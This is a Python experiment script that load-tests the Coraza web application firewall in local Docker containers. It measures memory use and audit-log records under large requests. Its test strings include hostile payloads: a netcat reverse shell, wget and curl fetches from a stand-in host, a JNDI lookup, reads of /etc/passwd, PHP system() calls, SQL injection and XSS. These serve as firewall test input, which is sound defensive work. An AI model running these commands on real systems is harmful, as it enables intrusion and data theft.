"""큰 요청 하나로 Coraza가 메모리 한도를 넘는 원인과, 감사 로그 부분을 바꾼 뒤의 기록을 로컬 Docker로 확인한다.

1. 매니페스트와 같은 조건(coraza-run.sh, uid 1000, 권한 제한)으로 컨테이너를 매번 새로 띄우고, 감사 로그 부분,
   메모리 한도, 본문 한도, 점수 기준을 바꿔 가며 공격 값이 많은 요청 하나를 보내 최고 메모리와 감사 줄을 본다.
2. 같은 요청을 동시에 여러 개 보낸다.
3. 바꾸기 전(ABFHKZ)과 바꾼 뒤(ABFHZ) 설정으로 요청 세트 v0를 보내 요청마다 막혔는지, 걸린 규칙, 막은 규칙을 비교한다.
   모든 규칙이 관측인 상태와, 정책 재로드 실험이 차단으로 올린 규칙을 켠 상태에서 한 번씩 한다.

Docker만 있으면 된다. 저장소 루트에서 실행:
  uv run --project services/agent python experiments/probe-coraza-large-request/run.py \
    experiments/probe-coraza-large-request/results
"""

import http.client
import importlib.util
import json
import platform
import re
import sys
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
from datetime import UTC, datetime
from pathlib import Path
from types import ModuleType
from urllib.parse import quote

ROOT = Path(__file__).resolve().parents[2]
RELOAD = ROOT / "experiments" / "probe-coraza-policy-reload"
RUN_SCRIPT = ROOT / "deploy" / "overlays" / "local" / "coraza-run.sh"
NETWORK = "dl-exp-large"
BEFORE, AFTER = "ABFHKZ", "ABFHZ"
ATTACK_VALUE = "';cat /etc/passwd|sh -c id<script>alert(1)</script>' or 1=1--"
FORM, JSON_TYPE = "application/x-www-form-urlencoded", "application/json"
OLD_MEMORY = "256m"  # 고치기 전 매니페스트의 메모리 한도
IMAGE_BODY_LIMIT = 13107200  # 이미지의 CORAZA_REQ_BODY_LIMIT 기본값
RULE_ID = re.compile(r'\[id "(\d+)"]')


def load_reload_probe(name: str) -> ModuleType:
    """정책 재로드 실험의 함수를 쓴다. 두 설정을 나란히 돌리려고 이름을 달리해 두 번 읽는다."""
    spec = importlib.util.spec_from_file_location(name, RELOAD / "run.py")
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


base = load_reload_probe("policy_reload")
docker = base.docker


def form(args: int) -> bytes:
    return "&".join(f"a{i}={quote(ATTACK_VALUE)}" for i in range(args)).encode()


def json_body(args: int) -> bytes:
    return json.dumps({f"a{i}": ATTACK_VALUE for i in range(args)}).encode()


SHORT_ATTACK = (
    "';cat /etc/passwd|sh -c id;<script>alert(1)</script><img src=x onerror=alert(1)>' or 1=1--"
    " union select 1,2 from information_schema.tables;sleep(5) <?php system($_GET[1]);?>"
    " ${jndi:ldap://x/a} ../../../../etc/passwd java.lang.Runtime"
)
# 더 많은 규칙에 걸리게 종류를 늘린 것.
WIDE_ATTACK = SHORT_ATTACK + (
    " <iframe src=javascript:alert(1)> <svg/onload=alert(1)> eval(String.fromCharCode(1)) document.cookie"
    " ; nc -e /bin/sh 1.1.1.1 1; wget http://x/a; curl http://x/a; /bin/bash -c ls; $(id); `id`; {{7*7}}"
    " base64_decode($x); phpinfo(); O:8:\"stdClass\":0:{} process.env require('child_process').exec('id') __proto__"
    " ..\\..\\windows\\win.ini .htaccess .git/config xp_cmdshell waitfor delay '0:0:5'-- benchmark(1000000,md5(1))"
    " having 1=1 /*!50000 select*/ sqlmap http://169.254.169.254/latest/meta-data java.lang.ProcessBuilder"
    " T(java.lang.Runtime) file:///etc/passwd php://input data:text/html;base64,xx @import '' order by 1"
    " ; vbscript:msgbox(1) expression(alert(1)) $_POST[x] <?= 1 ?>"
)
ATTACK_COOKIES = "; ".join(f"c{i}='or 1=1--" for i in range(900))


def heavy(kind: str, limit: int) -> bytes:
    """본문 한도를 거의 채우는 JSON. 필드는 인자 수 상한(1000) 아래에서 들어가는 만큼 넣는다."""
    if kind == "values":  # 이름은 짧게, 값은 길게
        size = int((limit // 999 - 14) * 0.97)
        return json.dumps({f"a{i}": (WIDE_ATTACK * (size // len(WIDE_ATTACK) + 1))[:size] for i in range(999)}).encode()
    attack = SHORT_ATTACK if kind == "short" else WIDE_ATTACK
    fields = min(999, limit // (len(json.dumps(attack)) * 2 + 8))
    repeat = max(1, limit // fields // len(json.dumps(attack)) - 1)  # 한도가 크면 값을 늘려 채운다.
    return json.dumps({f"{attack}{i}": " ".join([attack] * repeat) for i in range(fields)}).encode()


def post(port: int, path: str, body: bytes, content_type: str, cookie: str | None = None) -> int | str:
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=180)
    try:
        headers = {"Host": "juice-shop.lab", "Content-Type": content_type}
        conn.request("POST", path, body, headers | ({"Cookie": cookie} if cookie else {}))
        return conn.getresponse().status
    except (OSError, http.client.HTTPException) as e:
        return type(e).__name__
    finally:
        conn.close()


@dataclass(frozen=True)
class Case:
    """컨테이너 하나에 보낼 요청과, 매니페스트에서 바꿀 설정."""

    group: str
    request: str
    body: bytes
    content_type: str = FORM
    cookie: str | None = None
    parts: str = AFTER
    memory: str = base.MEMORY_LIMIT
    body_limit: str = base.BODY_LIMIT
    threshold: str = base.ANOMALY_THRESHOLD
    parallel: int = 1


def run_case(slot: int, image: str, case: Case) -> dict[str, object]:
    """매니페스트와 같은 조건으로 새 컨테이너를 띄워 요청을 보낸다. 뒤에 앱이 없어 통과한 요청은 502를 받는다."""
    name, port = f"dl-exp-large-{slot}", 18100 + slot
    total = 1 if case.parallel == 1 else case.parallel * 3
    with tempfile.TemporaryDirectory() as policy_dir:
        docker(
            "run", "-d", "--name", name, "--user", "1000:1000", "--memory", case.memory,
            "--cap-drop", "ALL", "--cap-add", "NET_BIND_SERVICE", "-p", f"127.0.0.1:{port}:8080",
            "-e", "BACKEND=127.0.0.1:9", "-e", "PORT=8080",
            "-e", f"ANOMALY_INBOUND={case.threshold}", "-e", f"ANOMALY_OUTBOUND={case.threshold}",
            "-e", "CORAZA_AUDIT_ENGINE=On", "-e", f"CORAZA_AUDIT_LOG_PARTS={case.parts}",
            "-e", f"CORAZA_REQ_BODY_LIMIT={case.body_limit}",
            "-v", f"{policy_dir}:/opt/defenseloop/policy:ro",
            "-v", f"{RUN_SCRIPT}:/opt/defenseloop/run/coraza-run.sh:ro",
            image, "sh", "/opt/defenseloop/run/coraza-run.sh",
        )  # fmt: skip
        try:
            for _ in range(60):
                if post(port, "/ready", b"q=1", FORM) == 502:
                    break
                time.sleep(0.5)
            with ThreadPoolExecutor(case.parallel) as pool:
                sent = pool.map(lambda _: post(port, "/large", case.body, case.content_type, case.cookie), range(total))
                statuses = [str(s) for s in sent]
            time.sleep(1.5)
            state = docker("inspect", "-f", "{{.State.Status}} {{.State.ExitCode}} {{.State.OOMKilled}}", name).split()
            peak = docker("exec", name, "cat", "/sys/fs/cgroup/memory.peak") if state[0] == "running" else None
            records = [r for r in base.probe.audit_records(docker("logs", name))
                       if r[1]["transaction"]["request"]["uri"] == "/large"]  # fmt: skip
        finally:
            docker("rm", "-f", name, check=False)
    size, record = records[-1] if records else (None, None)
    return {
        "request": case.request,
        "bodyBytes": len(case.body),
        "parts": case.parts,
        "memoryLimit": case.memory,
        "bodyLimit": int(case.body_limit),
        "anomalyThreshold": int(case.threshold),
        "parallel": case.parallel,
        "statuses": {s: statuses.count(s) for s in sorted(set(statuses))},
        "container": {"status": state[0], "exitCode": int(state[1]), "oomKilled": state[2] == "true"},
        "memoryPeakBytes": int(peak) if peak else None,
        "lastAuditRecord": record and {
            "bytes": size,
            "messages": len(record.get("messages") or []),
            "interrupted": record["transaction"]["is_interrupted"],
        },
    }  # fmt: skip


def cases() -> list[Case]:
    out = [
        Case("growth", f"폼 인자 {n}개", form(n), parts=parts, memory="1500m")
        for parts in (BEFORE, "ABFKZ", AFTER) for n in (50, 100, 200)
    ]  # fmt: skip
    for parts, n, memory in (
        (BEFORE, 300, OLD_MEMORY), (BEFORE, 300, base.MEMORY_LIMIT),
        ("ABFKZ", 300, OLD_MEMORY), (AFTER, 300, OLD_MEMORY),
        ("ABFKZ", 999, OLD_MEMORY), (AFTER, 999, OLD_MEMORY), (AFTER, 1000, OLD_MEMORY),
    ):  # fmt: skip
        out.append(Case("limited", f"폼 인자 {n}개", form(n), parts=parts, memory=memory))
    out.append(Case("limited", "JSON 필드 999개", json_body(999), JSON_TYPE, memory=OLD_MEMORY))
    for parts in (BEFORE, AFTER):
        out.append(Case("limited", "쿠키 900개", b"q=1", cookie=ATTACK_COOKIES, parts=parts, memory=OLD_MEMORY))
    for limit, repeat in ((base.BODY_LIMIT, 3), ("524288", 1)):
        out += [
            Case("bodyLimit", kind, heavy(kind, int(limit)), JSON_TYPE, ATTACK_COOKIES, body_limit=limit)
            for kind in ("short", "wide", "values") for _ in range(repeat)
        ]  # fmt: skip
    out.append(Case("bodyLimit", "over", b"q=" + b"a" * int(base.BODY_LIMIT)))
    out.append(Case("bodyLimit", "wide", heavy("wide", IMAGE_BODY_LIMIT), JSON_TYPE, ATTACK_COOKIES,
                    body_limit=str(IMAGE_BODY_LIMIT)))  # fmt: skip
    out += [Case("threshold", "폼 인자 205개", form(205), threshold=t) for t in ("10000", base.ANOMALY_THRESHOLD)]
    out += [
        Case("parallel", f"폼 인자 {n}개", form(n), memory=memory, parallel=20)
        for n, memory in ((300, OLD_MEMORY), (300, base.MEMORY_LIMIT), (999, base.MEMORY_LIMIT))
    ]
    return out


def memory_runs(image: str) -> dict[str, list[dict[str, object]]]:
    """요청 하나짜리는 넷씩 함께, 동시 요청은 하나씩 돌린다."""
    numbered = list(enumerate(cases()))
    rows: dict[str, list[dict[str, object]]] = {}
    for workers, parallel in ((4, False), (1, True)):
        batch = [(i, c) for i, c in numbered if (c.parallel > 1) == parallel]
        with ThreadPoolExecutor(workers) as pool:
            for (_, case), row in zip(batch, pool.map(lambda x: run_case(x[0], image, x[1]), batch), strict=True):
                rows.setdefault(case.group, []).append(row)
    return rows


def audit(log: str, parts: str) -> dict[str, dict[str, object]]:
    """시험 ID → 기록. 규칙 ID는 K가 있으면 구조화된 data.id에서, 없으면 메시지에서 읽어 서로 독립인 값을 비교한다."""
    out: dict[str, dict[str, object]] = {}
    for _, record in base.probe.audit_records(log):
        tx = record["transaction"]
        test_id = (tx["request"]["headers"].get(base.generate.TEST_ID_HEADER.lower()) or [None])[0]
        if test_id is None:
            continue
        rules, denied = [], None
        for m in record.get("messages") or []:
            rule = str(m["data"]["id"]) if "K" in parts else RULE_ID.findall(m["error_message"])[-1]
            rules.append(rule)
            if denied is None and re.match(r'\[client "[^"]*"] Coraza: Access denied', m["error_message"]):
                denied = rule
        out[test_id] = {"blocked": tx["is_interrupted"], "rules": list(dict.fromkeys(rules)), "deniedBy": denied}
    return out


def request_set(slot: int, parts: str, images: dict[str, str], policy: str) -> dict[str, dict[str, object]]:
    """설정마다 Juice Shop을 따로 띄워 같은 상태에서 시작한다."""
    run = load_reload_probe(f"policy_reload_{slot}")
    run.NETWORK, run.AUDIT_PARTS = NETWORK, parts
    run.JUICE, run.CORAZA = f"dl-exp-large-juice-{slot}", f"dl-exp-large-coraza-{slot}"
    run.JUICE_PORT, run.CORAZA_PORT = 18180 + slot, 18190 + slot
    with tempfile.TemporaryDirectory() as tmp:
        try:
            docker(
                "run", "-d", "--name", run.JUICE, "--network", NETWORK, "-p", f"127.0.0.1:{run.JUICE_PORT}:3000",
                images["juiceShop"],
            )  # fmt: skip
            run.probe.wait_ok(run.JUICE_PORT, {}, 180)
            run.start_coraza(images["coraza"], tmp)
            run.probe.wait_ok(run.CORAZA_PORT, {}, 60)
            sent = run.replay("observe")
            (Path(tmp) / "defenseloop.conf").write_text(policy, encoding="utf-8", newline="\n")
            if run.wait_loaded(policy, 60) is None:
                sys.exit("정책이 반영되지 않았다.")
            sent += run.replay("block")
            records = audit(docker("logs", run.CORAZA), parts)
        finally:
            docker("rm", "-f", run.CORAZA, run.JUICE, check=False)
    return {f"{r['run']}-{r['testId']}": {"status": r["status"], **records[f"{r['run']}-{r['testId']}"]} for r in sent}


def main() -> None:
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    out = Path(sys.argv[1])
    out.mkdir(parents=True, exist_ok=True)
    images = {
        "coraza": base.probe.image("deploy/overlays/local/coraza.yaml"),
        "juiceShop": base.probe.image("deploy/base/juice-shop.yaml"),
    }
    promoted = json.loads((RELOAD / "results" / "summary.json").read_text(encoding="utf-8"))["policy"]["promotedRules"]
    policy = "".join(f'SecRuleUpdateActionById {r} "deny,status:403"\n' for r in promoted)
    docker("network", "create", NETWORK)
    try:
        with ThreadPoolExecutor(2) as pool:
            before, after = pool.map(lambda a: request_set(*a, images, policy), [(0, BEFORE), (1, AFTER)])
    finally:
        docker("network", "rm", NETWORK, check=False)
    # 메모리를 재는 동안 다른 컨테이너가 CPU를 나눠 쓰지 않게 요청 세트 뒤에 한다.
    memory = memory_runs(images["coraza"])
    with (out / "requests.jsonl").open("w", encoding="utf-8", newline="\n") as f:
        for key in before:
            row = {"request": key, BEFORE: before[key], AFTER: after[key]}
            f.write(json.dumps(row, ensure_ascii=False) + "\n")
    summary = {
        **memory,
        "requestSet": {
            "requests": len(before),
            "sameRequests": before.keys() == after.keys(),
            "matched": sum(bool(r["rules"]) for r in after.values()),
            "blocked": {BEFORE: sum(bool(r["blocked"]) for r in before.values()),
                        AFTER: sum(bool(r["blocked"]) for r in after.values())},
            "different": sorted(k for k in before if before[k] != after[k]),
            "blockedWithoutDenyingRule": sorted(k for k, r in after.items() if r["blocked"] and r["deniedBy"] is None),
        },
    }  # fmt: skip
    env = {
        "kind": "local-probe",
        "note": "로컬 Docker에서 한 번 돌린 동작 확인. 성능·탐지 수치로 쓰지 않는다.",
        "date": datetime.now(UTC).date().isoformat(),
        "os": platform.platform(),
        "docker": docker("version", "--format", "{{.Server.Version}}").strip(),
        "requestSet": f"{base.generate.VERSION} seed {base.generate.SEED}",
        "attackValue": ATTACK_VALUE,
        "images": images,
    }
    for name, value in (("summary", summary), ("env", env)):
        text = json.dumps(value, indent=2, ensure_ascii=False) + "\n"
        (out / f"{name}.json").write_text(text, encoding="utf-8", newline="\n")
    print(json.dumps(summary, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
